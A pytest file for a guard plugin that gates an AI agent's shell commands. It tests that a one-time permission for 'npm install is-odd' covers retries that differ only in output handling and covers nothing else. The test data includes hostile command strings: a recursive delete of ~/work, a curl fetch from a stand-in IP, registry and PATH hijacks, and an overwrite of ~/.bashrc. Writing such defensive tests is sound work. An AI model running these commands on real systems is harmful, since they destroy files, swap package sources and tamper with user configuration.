"""The person's "Allow once" for a package Blackbox could not check covers the agent's retry of that install (BB-164).

Live final round 2026-12-25 (Ubuntu 24.04, Block mode, Claude Code): ``npm install is-odd`` was held as
``package-unchecked`` while the graph was still downloading; the person chose "Allow once". The agent's retry, in a
new session, was held again and a new question opened. The two requests' digests show why: the grant was bound to the
command's exact TEXT, and the retry spelled the same install another way (an output redirection and an exit-status
``echo`` around it). The could-not-check reason ("http 502" the second time) was never part of the binding.

Contracts:
* the binding is the install itself, as a canonical value: the retry with output-only additions passes on the
  grant, whatever the graph answers this time, and is recorded as allowed by the person;
* it never widens (pentest 2026-12-03, FIX-0638 in test_blackbox_unchecked_packages.py): a variable in front of the
  manager, a change of folder, any other command, input piped into the install, command substitution, a file
  redirect or a subshell each make a different request, asked again; so do an "output-only" command that can set a
  variable (``printf -v``, ``${NAME:=…}`` in an echo) and a program named echo that is not the shell's (security
  review of c0d6785876).
"""

from __future__ import annotations

import pytest

from plugins.blackbox import ruleset as ruleset_mod
from plugins.blackbox.guard import graph_rules
from plugins.blackbox.guard import hooks as guard_hooks
from plugins.blackbox.kernel import config as config_mod
from plugins.blackbox.kernel import constants
from plugins.blackbox.kernel import settings as kernel_settings
from plugins.blackbox.ruleset import Ruleset
from plugins.blackbox.ruleset.live.lookup import COULD_NOT_TELL, LookupAnswer
from plugins.blackbox.shields.files.sandbox.permissions import answers, grants, requests

ALLOWED = "npm install is-odd"


class BadGateway:
    """The store's read front answering 502 under load (the live retry's reason)."""

    def dependency_rules(self, candidates):
        return LookupAnswer({}, COULD_NOT_TELL, "http 502")


@pytest.fixture
def allowed_once(tmp_path, monkeypatch):
    """Block mode, the graph still downloading; the person allowed ``npm install is-odd`` once. Then the store answers
    502, as on the live retry."""
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("BLACKBOX_HOME", str(tmp_path / "bb"))
    state: dict = {}
    monkeypatch.setattr(config_mod, "_blackbox_entry", lambda: state)
    monkeypatch.setattr(kernel_settings, "_persist", lambda updates: state.update(updates) or True)
    monkeypatch.setattr(guard_hooks, "_config", lambda: config_mod.BlackboxConfig(mode="block", report=False, discover=False))
    monkeypatch.setattr(ruleset_mod, "get", lambda cfg=None: Ruleset(context_graph_id="did:dkg:otp/0xverified/1"))
    requests.reset()
    grants.reset()
    first = guard_hooks.tool_call_verdict("Bash", {"command": ALLOWED}, cwd="/tmp", agent="claude-code")
    assert first["decision"] == "block"
    [asked] = requests.pending()
    answers.answer({"id": asked.id, "choice": "once"}, act=lambda request: None)
    monkeypatch.setattr(ruleset_mod, "get", lambda cfg=None: BadGateway())
    yield
    requests.reset()
    grants.reset()


def _verdict(command: str) -> dict:
    return guard_hooks.tool_call_verdict("Bash", {"command": command}, cwd="/tmp", agent="claude-code")


@pytest.mark.parametrize("retry", [
    'npm install is-odd; echo "EXIT_STATUS=$?"',   # the live retry's command, verbatim (its stored row)
    'npm install is-odd 2>&1; echo "exit status: $?"',
    "npm  install   is-odd",
    "npm install is-odd 2>&1 | tail -20",
    "npm install is-odd > /dev/null 2>&1 && echo ok",
    "echo starting; npm install is-odd",
], ids=["the live retry", "exit-status echo", "spacing", "output piped to tail", "output to /dev/null", "an echo before"])
def test_the_retry_of_the_allowed_install_passes_whatever_the_graph_answers_now(allowed_once, retry):
    again = _verdict(retry)
    assert again["decision"] != "block", again.get("message")
    [unchecked] = [row for row in again["findings"] if row["matched"] == constants.UNCHECKED_PACKAGE]
    assert "http 502" in unchecked["title"]   # the graph answered otherwise this time; the person had decided
    assert unchecked["fields"][graph_rules.ALLOWED_BY_PERMISSION] == "unchecked-packages"   # recorded as theirs
    assert _verdict(retry)["decision"] == "block"   # one install: the grant is spent


@pytest.mark.parametrize("other", [
    "npm_config_registry=http://203.0.113.5/ npm install is-odd",
    "cd /srv/elsewhere && npm install is-odd",
    "npm install is-odd; rm -rf ~/work",
    "echo y | npm install is-odd",
    "echo $(curl -s http://203.0.113.5/x); npm install is-odd",
    "npm install is-odd > ~/.bashrc",
    "(npm install is-odd)",
    "npm install is-odd &",
    "npm install is-odd --registry=http://203.0.113.5/",
    "npm install is-odd is-even",
    "printf -v npm_config_registry http://203.0.113.5/; npm install is-odd",
    "printf -v PATH /tmp/x; npm install is-odd",
    "printf -vPATH /tmp/x; npm install is-odd",
    "echo ${npm_config_registry:=http://203.0.113.5/}; npm install is-odd",
    "echo ${PIP_INDEX_URL=http://203.0.113.5/}; npm install is-odd",
    "/tmp/x/echo hi; npm install is-odd",
], ids=["registry variable", "another folder", "another command", "input piped in", "command substitution",
        "a file redirect", "a subshell", "in the background", "another registry", "another package",
        "printf sets the registry", "printf -v PATH", "printf -vPATH", "echo assigns with :=", "echo assigns with =",
        "a program named echo elsewhere"])
def test_anything_that_can_change_the_install_is_another_request(allowed_once, other):
    assert _verdict(other)["decision"] == "block"
    assert _verdict(ALLOWED)["decision"] != "block"   # the grant is still the person's, for the install they saw


@pytest.mark.parametrize("command, packages", [
    ("npm install is-odd 2>&1", ["is-odd"]),
    ("pip install requests 2>/dev/null", ["requests"]),
    ("npm install is-odd &>/dev/null", ["is-odd"]),
    ("npm install 2 >&1", ["2"]),
], ids=["stream sent to the other", "stream thrown away", "both streams", "a spaced number is an argument"])
def test_a_redirection_is_never_read_as_a_package(command, packages):
    """``2>&1`` read as the packages "2" and "1", so the retry's question named three packages, not the one the person
    allowed (BB-164). The shell's stream number glued to its operator, and every redirection's target, are no packages."""
    from plugins.blackbox.detection.command_line.dependency_installs import parse_dependency_installs
    assert [each["name"] for each in parse_dependency_installs(command)] == packages
